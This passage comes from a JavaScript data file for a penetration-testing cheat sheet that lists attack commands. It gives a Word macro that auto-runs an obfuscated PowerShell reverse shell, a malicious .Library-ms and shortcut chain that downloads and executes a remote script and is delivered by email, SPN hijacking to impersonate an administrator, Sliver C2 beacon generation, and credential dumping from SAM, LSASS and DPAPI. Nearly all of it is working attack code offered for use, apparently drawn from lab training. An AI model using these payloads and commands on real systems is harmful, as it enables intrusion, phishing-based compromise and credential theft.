d-----        \t3/31/2022  \t12:34 PM               \tDepartment Shares
d-----        \t4/7/2022   \t2:31 PM                \t\tExtraSids
d-----        \t9/15/2018  \t12:19 AM               \tPerfLogs

##### END EXPLOITATION`
                    },
                ]
            },
        ]
    },
    {
        chapter: "5. Miscellaneous attacks",
        chapter_commands: [
            {
                "title": "Read .vhd/ .vhdx SAM hashes",
                "explanation": "",
                "language": synt_bash,
                "command": "vhd/ vhdx extraction # read SAM hashes from .vhd or .vhdx file",
                "command_variation": `##### REQUIREMENTS:
# you can reach a .vhd or .vhdx file on a remote share (SMB) or locally

##### reference:
# HTB Bastion box - https://www.youtube.com/watch?v=2j3FNp5pjQ4

##### START exploitation
# step 1: mount the .vhd or .vhdx file (if accessible via SMB share)
mount -t cifs //{{RHOST}}/<remote_share> <local_mount_folder> -o username={{USERNAME}},password='{{PASSWORD}}',ro,vers=2.0

# Step 2: OPTION 1: list the content of the .vhd or .vhdx file (using 7zip) or extract it
7z l <path_to_vhd_or_vhdx_file>
7z x <path_to_vhd_or_vhdx_file> -o<output_folder>

# Step 2: OPTION 2: mount the .vhd or .vhdx file using 'guestmount'
# install libguestfs-tools if not already installed
sudo apt-get install libguestfs-tools

# mount the .vhd or .vhdx file (read-only)
sudo guestmount --add /path/to/mounted/file.vhd --inspector --ro -v /mnt/local_vhd_mountpoint

# Step 3: navigate to '/mnt/local_vhd_mountpoint/Windows/system32/config' and extract the hashes from the installation
cd /mnt/local_vhd_mountpoint/Windows/System32/config

# Retrieve the hashes of the vhd/vhdx installation
secretsdump.py -sam SAM -system SYSTEM LOCAL

# NOTE:
# 1. The first part of the hash (aad3b435b51404eeaad3b435b51404ee) is not used anymore, therefore it will always have the same value
# 2. When the second part of the hash starts with '31d6' - it is a blank password
# 3. when on a DC - also retrieve the ntds.dit file

##### END EXPLOITATION`
            },
            {
                "title": "Malicious macro file (.doc)",
                "explanation": "Generate a malicious macro file",
                "language": synt_bash,
                "command": "Malicious macro file (.doc)",
                "command_variation": `##### REQUIREMENTS:
# Software that can generate a .doc file with macros, e.g. Microsoft Word or LibreOffice

##### REFERENCE:
# OSCP course: client-side attacks
# PG-box: hepet (libreoffice - malicious macro https://github.com/0bfxgh0st/MMG-LO)

##### START exploitation
# 1. Create a word file with the .doc format (Word 97-2003 Document)
mymacro.doc

# 2. Open the document in Word and within the menu
A. Click on 'View' in the navbar
B. Click on 'Macros' (right side after clicking on view)

# 3. Create the macro
A. Fill in the macro name under 'Macro name', e.g. 'MyMacro.doc'
B. Select the 'Macros in' option to be 'mymacro.doc' (Dropdown menu - name of the file)
C. Click on 'Create' 

# 4. Once navigated to the 'Microsoft Visual Basic for Applications' screen, do as follows
A. Add the following code for opening a basic "powershell" terminal
# --- START --- #
Sub AutoOpen()

  MyMacro
  
End Sub

Sub Document_Open()

  MyMacro
  
End Sub

Sub MyMacro()

  CreateObject("Wscript.Shell").Run "powershell"
  
End Sub
# --- END --- #

B. Click on the save icon to save the VBS Macro
C. Reopen the document to test it - a powershell prompt should appear

# 5. RESOURCES

# 5A. Character limit of VBS is 255 characters (except for variables)
# use the underlying script (python) to create a string variable with the command that is going to be used.

# --- START --- #
str="powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIAB...."
n=50

for ((i=0; i<\${#str}; i+=n)); do
    echo "Str = Str + \\"$\{str:i:n\}\\""
done
# --- END --- #

# 5B. Reverse shell payload example:
# --- START --- #
Sub AutoOpen()

  MyMacro
  
End Sub

Sub Document_Open()

  MyMacro
  
End Sub

Sub MyMacro()
  Dim Str As String
  Str = Str + "powershell.exe -nop -w hidden -enc "

  Str = Str + "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYw"
  Str = Str + "B0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0"
  Str = Str + "AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxAD"
  Str = Str + "YAOAAuADQANQAuADEANgAxACIALAA4ADAAKQA7ACQAcwB0AHIA"
  Str = Str + "ZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdA"
  Str = Str + "ByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0"
  Str = Str + "AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9AD"
  Str = Str + "sAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEA"
  Str = Str + "bQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJA"
  Str = Str + "BiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAg"
  Str = Str + "ADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAG"
  Str = Str + "IAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMA"
  Str = Str + "dABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZA"
  Str = Str + "BpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0"
  Str = Str + "AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAG"
  Str = Str + "sAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEA"
  Str = Str + "IAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQ"
  Str = Str + "BuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBr"
  Str = Str + "ACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAG"
  Str = Str + "EAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQA"
  Str = Str + "ZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZw"
  Str = Str + "BdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAo"
  Str = Str + "ACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG"
  Str = Str + "0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAA"
  Str = Str + "LAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOw"
  Str = Str + "AkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABj"
  Str = Str + "AGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA"
  
  CreateObject("Wscript.Shell").Run Str
  
End Sub
# --- END --- #

##### END EXPLOITATION`
            },
            {
                "title": "Malicious windows lib (.Library-ms)",
                "explanation": "Generate a malicious windows .Library-ms and .lnk file to achieve code execution",
                "language": synt_bash,
                "command": "Malicious windows lib (.Library-ms)",
                "command_variation": `##### REQUIREMENTS:
# 1. 'config.Library-ms', 'automatic_config.lnk' and 'Invoke-PowerShellTcp.ps1' served on a webdav share
# 2. A way to deliver the config.Library-ms file, so it mounts the webdav share and the user executes the automatic_config.lnk file

##### REFERENCE:
# https://hadi-al-halbouni.medium.com/oscp-survival-notes-701ee82aa0e

##### START exploitation

# Summary of the attack
A. You serve 'config.Library-ms', 'automatic_config.lnk' and 'Invoke-PowerShellTcp.ps1' on a webdav server
B. You set up a listener with nc
C. You deliver the 'config.Library-ms' (through SMTP or SMB) to the target
D. When the target user clicks on the 'config.Library-ms' file, it will automatically mount the target webdav server
E. The user sees the .lnk file, clicks on it
F. Code execution is achieved              

# 1. Setup a webdav service on your kali system - run on port 80
pip3 install wsgidav --break-system-packages
wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /mnt/webdav # /mnt/webdav = mountpoint on your system

# 2. Create the malicious config-library.ms file (save in webdav root)
A. Create an empty file with the name 'config.Library-ms'
B. Add the following (make sure to adjust your IP)

# --- START --- #
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
\t<name>@windows.storage.dll,-34582</name>
\t<version>6</version>
\t<isLibraryPinned>true</isLibraryPinned>
\t<iconReference>imageres.dll,-1000</iconReference>
\t<templateInfo>
\t<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
\t</templateInfo>
\t<searchConnectorDescriptionList>
\t\t<searchConnectorDescription>
\t\t\t<isDefaultSaveLocation>true</isDefaultSaveLocation>
\t\t\t<isSupported>false</isSupported>
\t\t\t<simpleLocation>
\t\t\t\t<url>http://{{LHOST}}</url>
\t\t\t</simpleLocation>
\t\t</searchConnectorDescription>
\t</searchConnectorDescriptionList>
</libraryDescription>
# --- END --- #

# 3. Create a '.lnk' file with the following content (windows shortcut) - also setup a listener and a webserver
# (save in webdav root)
powershell.exe -c "IEX(New-Object Net.WebClient).DownloadString('http://{{LHOST}}:80/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {{LHOST}} -Port {{LPORT}}"
rlwrap nc -lvnp {{LPORT}}

# 4. Save the script 'Invoke-PowerShellTcp.ps1' to your webdav root
cp Invoke-PowerShellTcp.ps1 /mnt/webdav

# 5A. Deliver using SWAKS (SMTP - port 25/587)
# use --port if needed to specify a different port
swaks --to RECIEVER@example.com --from SENDER@example.com -ap --attach @config.Library-ms --server {{RHOST}} --body @config.Library-ms --header "Subject: Urgent Configuration Setup"

##### END EXPLOITATION`
            },
            {
                "title": "SPN Hijacking",
                "explanation": "Hijack SPNs to impersonate a privileged user and obtain a service ticket for a high-value target in the domain.",
                "language": synt_bash,
                "command": "SPN hijacking",
                "command_variation": `##### REQUIREMENTS:
# 1. Write access to SPNs on both the source and target computer/user accounts
# 2. Constrained delegation (with or without protocol transition) configured for the SPNs you control
# 3. The ability to impersonate a privileged user (not in Protected Users / not marked as sensitive)

##### REFERENCE:
# https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained

##### START exploitation

# Summary of the attack
# Move SPNs from a low-value target (e.g., WEB01$) to a high-value target (e.g., DC01$).
# Since constrained delegation allows impersonation to those SPNs, you can now obtain
# a service ticket for the DC by impersonating a privileged user.

# 1. show SPNs listed in the KCD configuration
findDelegation.py "{{DOMAIN}}.{{ROOTDNS}}"/"{{USERNAME}}":'{{PASSWORD}}'

# 2. view the SPN's of machine_account_1$ and machine_account_2$
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1\$' -q '{{RHOST}}'
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2\$' -q '{{RHOST}}'

# 3. remove specific SPNs from machine_account_1$ (-r option)
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1\$' -s 'REMOVE/SPN.{{DOMAIN}}.{{ROOTDNS}}' -r {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_1\$' -s 'REMOVE/SPN.{{DOMAIN}}.{{ROOTDNS}}' -r {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 4. add the removed SPNs from step 3 to machine_account_2$
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2\$' -s 'ADD/SPN.{{DOMAIN}}.{{ROOTDNS}}' {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}
addspn -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' -t 'machine_account_2\$' -s 'ADD/SPN.{{DOMAIN}}.{{ROOTDNS}}' {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 5. request a service ticket, as the administrator user, since the user a.white_adm has delegationrights to the 'HTTP/WEB01.pirate.htb' and 'HTTP/WEB01' SPN
impacket-getST -spn '<PROTO>/{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -impersonate "administrator" '{{DOMAIN}}'/'{{USERNAME}}':'{{PASSWORD}}' -altservice 'CIFS/{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -dc-ip {{RHOST}}

### --- EXAMPLE SCENARIO --- ###
# 1. show SPNs listed in the KCD configuration
findDelegation.py "pirate.htb"/"a.white_adm":'Password@123'

# OUTPUT: 
# AccountName\tAccountType\tDelegationType\t\t\t\t\tDelegationRightsTo\t\tSPN 
# -----------\t\t-----------\t\t\t----------------------------------\t\t\t\t---------------------\t\t\t----------
# DC01$\t\tComputer\t\tUnconstrained\t\t\t\t\tN/A\t\t\t\t\tYes        
# a.white_adm\tPerson\t\t\tConstrained w/ Protocol Transition\thttp/WEB01.pirate.htb\tYes        
# a.white_adm\tPerson\t\t\tConstrained w/ Protocol Transition\tHTTP/WEB01\t\t\tYes

# 2. view the SPN's of web01$ and dc01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01\$' -q '10.129.17.89'
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01\$' -q '10.129.17.89'

# 3. remove the 'HTTP/WEB01.pirate.htb' SPN and 'HTTP/WEB01' from web01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01$' -s 'HTTP/WEB01.pirate.htb' -r dc01.pirate.htb
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'web01$' -s 'HTTP/WEB01' -r dc01.pirate.htb

# 4. add the 'HTTP/WEB01.pirate.htb' SPN and 'HTTP/WEB01' to dc01$
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01$' -s 'HTTP/WEB01.pirate.htb' dc01.pirate.htb
addspn -u 'pirate\\a.white_adm' -p 'Password@123' -t 'dc01$' -s 'HTTP/WEB01' dc01.pirate.htb

# 5. request a service ticket, as the administrator user, since the user a.white_adm has delegationrights to the 'HTTP/WEB01.pirate.htb' and 'HTTP/WEB01' SPN
impacket-getST -spn 'HTTP/WEB01.pirate.htb' -impersonate "administrator" 'pirate'/'a.white_adm':'Password@123' -altservice 'CIFS/DC01.pirate.htb' -dc-ip 10.129.17.89
### --- EXAMPLE SCENARIO --- ###

##### END EXPLOITATION`
            },
        ]
    },
    {
        chapter: "6. C2 framework: sliver",
        chapter_commands: [
            {
                "title": "Utilizing 'sliver' C2 framework",
                "explanation": "Use the 'sliver' C2 framework to setup listeners/beacons, execute commands, port forward, enumerate the domain and attack credentials",
                "language": synt_bash,
                "command": "sliver C2 # startup, commands, port forwarding, beacons, armory, domain enumeration, credentials",
                "command_variation": ``,
                "command_list": [
                    {
                        "description": "initialize / startup",
                        "command": `# 1. Start the sliver-server
sliver-server

# Generate config
new-operator --name kali --lhost 127.0.0.1 --permissions all

# 2. Import the config in the sliver-client
sliver-client import kali_127.0.0.1.cfg

# 3. Start the sliver-client
sliver-client
`
                    },
                    {
                        "description": "execute commands",
                        "command": `# 1. execute a shell command
execute -o cmd /c "whoami /all"
execute -o powershell -ep bypass -c "whoami /all"
`
                    },
                    {
                        "description": "port forwarding",
                        "command": `# 1. Execute the following command (within an active session)
# Bind local port 50985 on your own operator host (the Sliver client, NOT the C2 server)
portfwd add --bind 127.0.0.1:50985 -r {{RHOST}}:5985

# connect as follows:
evil-winrm -i 127.0.0.1 -u '{{USERNAME}}' -p '{{PASSWORD}}' -P 50985

# 2. Remove a rule
portfwd rm -i <ID>

# 3. View all rules
portfwd`
                    },
                    {
                        "description": "listeners, beacons and sessions",
                        "command": `# generate a beacon with listeners
# 1. Setup a listener on {{LPORT}}
https -l {{LPORT}}
mtls -l {{LPORT}}

# 1B. list all listeners
jobs

# 2. Use the command info to retrieve c2 details
info
                
# 3A LINUX BEACONS               
generate beacon --http {{LHOST}}:{{LPORT}} --os linux --arch x86 --format elf --save /tmp
generate beacon --mtls {{LHOST}}:{{LPORT}} --os linux --arch x86 --format elf --save /tmp

# 3B WINDOWS BEACONS
generate beacon --http {{LHOST}}:{{LPORT}} --os windows --arch amd64 --format exe --save /tmp
generate beacon --mtls {{LHOST}}:{{LPORT}} --os windows --arch amd64 --format exe --save /tmp

# pratical beacon parameters
--jitter  # introduces randomness to callback times.
--seconds # sets callback interval.
--skip-symbols # disables obfuscation (less stealthy).

# 4. beacon interaction
# spawn a beacon from a session
beacons
use <ID>
interactive 

# list the number of tasks a beacon has
tasks
`
                    },
                    {
                        "description": "armory modules",
                        "command": `# 1. Execute the command (within an active session)
armory

# 2. Then execute to install a specific module
armory install <module>

# 3. Install all modules
armory install all`
                    },
                    {
                        "description": "domain enumeration",
                        "command": `# 1. utilize sharphound for domain enumeration (bloodhound compatible).
sharp-hound-4 -s -t 300 -- -c all --zipfilename sharphound_out.zip

# AD enumeration
# c2tc-domaininfo - gain generic information about the domain you are in
c2tc-domaininfo`
                    },
                    {
                        "description": "credential attacks",
                        "command": `# 1. dump the hashes
hashdump
                
# 2. dump LSA secrets
ps -e lsass
procdump --pid 524 --save /tmp/lsass.dmp
                
# 3. dump DPAPI creds
sharpdpapi machinecredentials`
                    },
                ]
            },
        ]
    }
]

